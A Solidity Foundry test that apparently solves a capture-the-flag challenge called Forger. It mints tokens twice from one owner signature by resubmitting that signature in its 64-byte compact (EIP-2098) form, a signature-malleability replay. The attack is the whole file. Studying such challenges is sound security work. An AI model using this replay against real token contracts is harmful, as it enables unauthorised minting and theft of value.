// SPDX-License-Identifier: MIT

pragma solidity ^0.8.30;

import { Test } from "forge-std/Test.sol";
import { Forger } from "../src/Forger.sol";
import { ForgerFactory } from "../src/ForgerFactory.sol";

contract ForgerSolverTest is Test {

    ForgerFactory public factory;
    Forger public forger;

    bytes signature = hex"f73465952465d0595f1042ccf549a9726db4479af99c27fcf826cd59c3ea7809402f4f4be134566025f4db9d4889f73ecb535672730bb98833dafb48cc0825fb1c";
    uint256 amount = 100 ether;
    address receiver = 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e;
    bytes32 salt = 0x044852b2a670ade5407e78fb2863c51de9fcb96542a07186fe3aeda6bb8a116d;
    uint256 deadline = 115792089237316195423570985008687907853269984665640564039457584007913129639935;

    function setUp() public {

        address player = vm.addr(1);

        factory = new ForgerFactory();
        forger = Forger(factory.createInstance(player));

    }

    /// Test Plan:
    /// 1. Get the 64 bytes signature from the 65 bytes one
    /// 2. Call createNewTokensFromOwnerSignature with 
    ///     65 bytes signature and then with the 64 bytes one from Forger
    /// 3. Assert

    function _getCompactSignature() internal view returns (bytes memory compactSig) {

        bytes32 r;
        bytes32 s;
        uint8   v;
        bytes memory sig = signature;           // local memory copy to point assembly at
        assembly {
            r := mload(add(sig, 0x20))          // first 32 bytes
            s := mload(add(sig, 0x40))          // next 32 bytes
            v := byte(0, mload(add(sig, 0x60))) // top byte of the 65th-byte word
        }
        bytes32 vs = bytes32(uint256(s) | (uint256(v - 27) << 255));
        compactSig = abi.encodePacked(r, vs);   // 32 + 32 = 64 bytes
    }

    function testForgerSolver() public {
        
        forger.createNewTokensFromOwnerSignature(
            signature,
            receiver,
            amount,
            salt,
            deadline
        );

        forger.createNewTokensFromOwnerSignature(
            _getCompactSignature(),
            receiver,
            amount,
            salt,
            deadline
        );

        assertGt(forger.totalSupply(), amount);
    }
}